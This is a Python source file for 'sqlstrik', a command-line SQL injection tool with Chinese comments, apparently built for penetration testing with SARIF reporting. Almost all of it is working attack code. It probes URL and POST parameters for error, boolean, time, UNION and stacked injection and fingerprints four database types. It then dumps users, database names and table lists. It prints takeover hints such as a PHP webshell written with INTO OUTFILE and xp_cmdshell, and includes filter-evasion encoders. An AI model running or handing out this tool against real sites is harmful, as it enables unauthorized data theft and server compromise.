#!/usr/bin/env python3
"""sqlstrik v1（条 32.5）：SQL 注入确定性专机——零模型（autoshot 路线），与 attack.py 解耦。
链路：参数发现 → 六类分诊（报错/布尔/时间/UNION/堆叠/inline）→ UNION 定列+回显位
      → DBMS 方言指纹 → dump（用户/库/表清单）→ 提权面提示 + tamper 编码。
结果 [Sev·CWE-89] 定级、JSON 战报、--sarif 出口（CWE-89 注入 / CWE-200 数据外带）。
用法：
  sqlstrik.py "http://t/page?id=1" --noproxy            # 全参数轮换分诊
  sqlstrik.py "http://t/page?id=1" -p id --deep --noproxy  # 指定参数深挖 dump
  可选：--post 'u=a&p=b'  --cookie 'k=v'  --tamper space2comment|between|randomcase|charencode
        --proxy URL（默认 0dcloud，打本地靶用 --noproxy）  --sarif
"""
import json
import re
import sys
import time
from urllib.parse import urlsplit, parse_qsl, urlencode, urlunsplit

import requests

SESS = requests.Session()
SESS.trust_env = False
PROXY = {"http": "http://127.0.0.1:17891", "https": "http://127.0.0.1:17891"}

# ── 层6 tamper：payload 出口编码（4 个常用）──
TAMPERS = {
    "space2comment": lambda s: s.replace(" ", "/**/"),
    "between": lambda s: re.sub(r"=\s*(\d+)", r"BETWEEN \1 AND \1", s),
    "randomcase": lambda s: "".join(c.upper() if i % 2 else c.lower() for i, c in enumerate(s)),
}  # charencode 不入：payload 值经 urlencode 会二次编码 %25 损坏

# ── 层4 DBMS 方言表：报错签名 / 版本 / 用户 / 库 / 延时模板 / 表清单 / 提权面 ──
DBMS = {
    "MySQL": {
        "err": r"You have an error in your SQL syntax|MariaDB|Warning:\s+mysql_|MySQLSyntaxError",
        "ver": "version()", "user": "user()", "db": "database()",
        "time": " AND SLEEP({d})",
        "tables": "(SELECT group_concat(table_name) FROM information_schema.tables WHERE table_schema=database())",
        "shell": "提权面：secure_file_priv 为空时 UNION SELECT '<?php system($_GET[c]);?>' INTO OUTFILE '/var/www/html/sh.php' 落 webshell",
    },
    "PostgreSQL": {
        "err": r"PG::|ERROR:\s+syntax error at or near|psycopg2",
        "ver": "version()", "user": "current_user", "db": "current_database()",
        "time": ";SELECT pg_sleep({d})",
        "tables": "(SELECT string_agg(tablename,',') FROM pg_tables WHERE schemaname='public')",
        "shell": "提权面：超级用户 COPY ... TO PROGRAM 直执命令 / lo_import 写大对象；先查 pg_roles.rolsuper",
    },
    "SQLite": {
        "err": r"SQLITE_ERROR|SQLite3?::|OperationalError|unrecognized token|syntax error|out of range",
        "ver": "sqlite_version()", "user": "", "db": "",
        "time": " AND LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB({n}))))",
        "tables": "(SELECT group_concat(name) FROM sqlite_master WHERE type='table')",
        "shell": "SQLite 无文件写原语，止于全库 dump（内网凭据/密钥常在表内）",
    },
    "MSSQL": {
        "err": r"Unclosed quotation mark|SQL Server|SqlClient",
        "ver": "@@version", "user": "SYSTEM_USER", "db": "DB_NAME()",
        "time": ";WAITFOR DELAY '0:0:{d}'",
        "tables": "(SELECT string_agg(name,',') FROM sys.tables)",
        "shell": "提权面：xp_cmdshell（sp_configure 重开）＝os-shell；先查 IS_SRVROLEMEMBER('sysadmin')",
    },
}
STACK_DBMS = ("PostgreSQL", "MSSQL")  # 延时模板本身是分号二段＝堆叠语法
TAG = lambda sev: f"[{sev}·CWE-89]"


class P:  # 注入点：URL/POST 参数之一，payload 按点类型闭合
    def __init__(self, url, method, params, idx, kind):
        self.url, self.method, self.params, self.idx, self.kind = url, method, params, idx, kind
        self.key = params[idx][0]

    def fire(self, payload, timeout=10):
        ps = list(self.params)
        ps[self.idx] = (self.key, payload)
        t0 = time.time()
        try:
            if self.method == "GET":
                sp = urlsplit(self.url)
                r = SESS.get(urlunsplit((sp.scheme, sp.netloc, sp.path, urlencode(ps), "")),
                             timeout=timeout)
            else:
                r = SESS.post(self.url, data=dict(ps), timeout=timeout)
            return r.status_code, r.text, time.time() - t0
        except requests.RequestException:  # IO 出口：超时/拒绝统一 (0,"",-1)
            return 0, "", -1

    def wrap(self, core):  # num：原值后直接拼；str：闭合引号（配平由 core 自带），-- 收注释
        v = self.params[self.idx][1]
        if self.kind == "num":
            return v + core
        return v + "'" + core + "--"


def maybe_tamper(payload, name):
    return TAMPERS[name](payload) if name in TAMPERS else payload


def diff(b, r):  # 布尔差分：状态码翻转 / 长度差 / 首段内容差
    return b[0] != r[0] or abs(len(b[1]) - len(r[1])) > 8 or b[1][:300] != r[1][:300]


def err_dbms(text):
    for name, d in DBMS.items():
        if re.search(d["err"], text, re.I):
            return name
    return None


def kind_of(v):
    return "str" if v and not v.lstrip("-").isdigit() else "num"


def discover(url, method, post):
    """层1：URL query / POST body 拆候选注入点"""
    sp = urlsplit(url)
    if method == "POST":
        ps = parse_qsl(post, keep_blank_values=True)
        return [P(url, "POST", ps, i, kind_of(v)) for i, (k, v) in enumerate(ps)]
    ps = parse_qsl(sp.query, keep_blank_values=True)
    base = urlunsplit((sp.scheme, sp.netloc, sp.path, "", ""))
    return [P(base, "GET", ps, i, kind_of(v)) for i, (k, v) in enumerate(ps)]


def union_cols(pt, tamper):
    n = 1
    while n <= 16:
        sc, tx, _ = pt.fire(maybe_tamper(pt.wrap(f" ORDER BY {n}"), tamper))
        if sc != 200 or err_dbms(tx):
            return n - 1
        n += 1
    return 0


def union_echo(pt, cols, tamper):
    marks = [f"sq1m{k}" for k in range(cols)]
    _, tx, _ = pt.fire(maybe_tamper(pt.wrap(" UNION SELECT " + ",".join(marks)), tamper))
    return [k + 1 for k, m in enumerate(marks) if m in tx]


def triage(pt, tamper):
    """层2：分诊。引号报错 → 布尔真伪对 → 四方言延时 → UNION 定列/回显。"""
    hits = {}
    base = pt.fire(pt.params[pt.idx][1])
    # 报错：单引号（str 闭合感知：原值+引号）
    sc, tx, _ = pt.fire(pt.params[pt.idx][1] + "'")
    hint = err_dbms(tx)
    if hint:
        hits["报错注入"] = f"HTTP {sc} 命中 {hint} 签名"
    # 布尔：真≈基线、伪≠真
    t_core = " AND 1=1" if pt.kind == "num" else " AND '1'='1'"
    f_core = " AND 1=2" if pt.kind == "num" else " AND '1'='2'"
    t = pt.fire(maybe_tamper(pt.wrap(t_core), tamper))
    f = pt.fire(maybe_tamper(pt.wrap(f_core), tamper))
    if not diff(base, t) and diff(t, f):
        hits["布尔盲注"] = f"真伪差分 len {len(t[1])}/{len(f[1])}（基线 {len(base[1])}）"
    # 时间盲：四方言延时 3s，阈值 2.5s
    for name, d in DBMS.items():
        core = d["time"].format(d=3, n=40000000)
        _, _, dt = pt.fire(maybe_tamper(pt.wrap(core), tamper), timeout=15)
        if dt >= 2.5:
            hits["时间盲注"] = f"{name} 延时 {dt:.1f}s"
            if name in STACK_DBMS:
                hits["堆叠查询"] = f"延时经 {name} 分号二段生效＝multi-statement 实锤"
            break
    # UNION 定列 + 回显位
    cols = union_cols(pt, tamper)
    echo = union_echo(pt, cols, tamper) if cols else []
    if cols:
        hits["UNION 注入"] = f"{cols} 列" + (f"，回显位 {echo}" if echo else "（无回显位，盲 UNION）")
    return hits, cols, echo, hint


def fingerprint(pt, cols, echo, hint, tamper):
    """层4：方言定档——hint 优先验，再遍历；回显版本次之；PG/MySQL version() 歧义按串内容判"""
    order = ([hint] if hint else []) + [n for n in DBMS if n != hint]
    for name in order:
        d = DBMS[name]
        pl = pt.wrap(" AND 1=2 UNION SELECT " + ",".join(d["ver"] if i + 1 == echo[0] else str(i + 1)
                                                         for i in range(cols)))
        _, tx, _ = pt.fire(maybe_tamper(pl, tamper))
        line = re.sub(r"<.*?>", " ", tx).strip().split("<br")[0].strip()
        m = re.search(r"\d+\.\d+\.\d+[^\s<|']*", line)
        if m:
            got = m.group(0)
            if "postgre" in line.lower() and name == "MySQL":
                name = "PostgreSQL"
            return name, got
    return None, None


def dump(pt, cols, echo, dbms_name, tamper):
    """层5：用户/库/表清单外带（回显位）"""
    d, slot, out = DBMS[dbms_name], echo[0], []

    def u_sel(expr):  # AND 1=2 压掉原行，页面只剩注入行，回显位即纯值
        pl = pt.wrap(" AND 1=2 UNION SELECT " + ",".join(expr if i + 1 == slot else str(i + 1)
                                                          for i in range(cols)))
        _, tx, _ = pt.fire(maybe_tamper(pl, tamper))
        line = re.sub(r"<.*?>", " ", tx).strip().split("<br")[0].strip()
        parts = [p.strip() for p in line.split("|")]
        return parts[slot - 1] if len(parts) >= slot else line

    if d["user"]:
        out.append(("user", u_sel(d["user"])))
    if d["db"]:
        out.append(("db", u_sel(d["db"])))
    tab = u_sel(d["tables"])
    out.append(("tables", tab))
    first = next((t for t in re.split(r",|\|", tab)
                  if t and not t.startswith(("sqlite_", "pg_", "information", "sys"))), None)
    if first:
        out.append(("first_table", first))
    return out


def sarif_write(out, results):
    sarif = {"$schema": "https://json.schemastore.org/sarif-2.1.0.json", "version": "2.1.0",
             "runs": [{"tool": {"driver": {"name": "sqlstrik",
                     "rules": [{"id": r} for r in sorted({x[0] for x in results})]}}, "results": []}]}
    for rule, sev, msg, uri in results:
        sarif["runs"][0]["results"].append({
            "ruleId": rule, "level": "error" if sev in ("Critical", "High") else "warning",
            "message": {"text": msg[:500]},
            "locations": [{"physicalLocation": {"artifactLocation": {"uri": uri}}}],
            "properties": {"severity": sev, "cwe": rule.split("·")[1].strip("]")}})
    json.dump(sarif, open(out, "w", encoding="utf-8"), ensure_ascii=False, indent=1)


def main():
    args = sys.argv[1:]
    if not args or args[0] in ("-h", "--help"):
        print(__doc__)
        return
    url = args[0]
    post = args[args.index("--post") + 1] if "--post" in args else None
    cookie = args[args.index("--cookie") + 1] if "--cookie" in args else None
    tamper = args[args.index("--tamper") + 1] if "--tamper" in args else None
    want_p = args[args.index("-p") + 1] if "-p" in args else None
    deep, noproxy = "--deep" in args, "--noproxy" in args
    if "--proxy" in args:
        pxy = args[args.index("--proxy") + 1]
        SESS.proxies.update({"http": pxy, "https": pxy})
    if cookie:
        SESS.headers["Cookie"] = cookie
    if not noproxy and "--proxy" not in args:
        SESS.proxies.update(PROXY)
    pts = discover(url, "POST" if post else "GET", post)
    if want_p:
        pts = [p for p in pts if p.key == want_p]
    host = urlsplit(url).netloc.replace(":", "_")
    print(f"[*] {len(pts)} 个候选注入点，tamper={tamper or '无'}")
    findings, sarif_r = [], []
    for pt in pts:
        print(f"\n── 参数 {pt.key}（{pt.kind}）──")
        hits, cols, echo, hint = triage(pt, tamper)
        if not hits:
            print("  [-] 未触发")
            continue
        for typ, ev in hits.items():
            sev = "Critical" if typ in ("UNION 注入", "报错注入", "堆叠查询") else "High"
            print(f"  {TAG(sev)} {typ}：{ev}")
            findings.append({"param": pt.key, "type": typ, "evidence": ev,
                             "severity": sev, "cwe": "CWE-89"})
            sarif_r.append((f"[{sev}·CWE-89]", sev, f"{typ}：{ev}", url))
        if cols and echo:  # 有回显位才走指纹+深挖
            name, ver = fingerprint(pt, cols, echo, hint, tamper)
            if name:
                print(f"  {TAG('Medium').replace('CWE-89','CWE-200')} DBMS＝{name} {ver}")
                findings.append({"param": pt.key, "type": "DBMS", "evidence": f"{name} {ver}",
                                 "severity": "Medium", "cwe": "CWE-200"})
                sarif_r.append(("[Medium·CWE-200]", "Medium", f"DBMS 指纹 {name} {ver}", url))
                if deep:
                    for k, v in dump(pt, cols, echo, name, tamper):
                        print(f"  [High·CWE-200] {k}＝{v[:120]}")
                        findings.append({"param": pt.key, "type": f"dump.{k}", "evidence": v,
                                         "severity": "High", "cwe": "CWE-200"})
                        sarif_r.append(("[High·CWE-200]", "High", f"{k}={v[:200]}", url))
                print(f"  [i] {DBMS[name]['shell']}")
    jf = f"/tmp/sqlstrik_{host}.json"
    json.dump({"url": url, "findings": findings}, open(jf, "w", encoding="utf-8"),
              ensure_ascii=False, indent=1)
    print(f"\n[+] 战报 {jf}（{len(findings)} 条）")
    if "--sarif" in args:
        sf = f"/tmp/sqlstrik_{host}.sarif"
        sarif_write(sf, sarif_r)
        print(f"[+] SARIF {sf}")


if __name__ == "__main__":
    main()
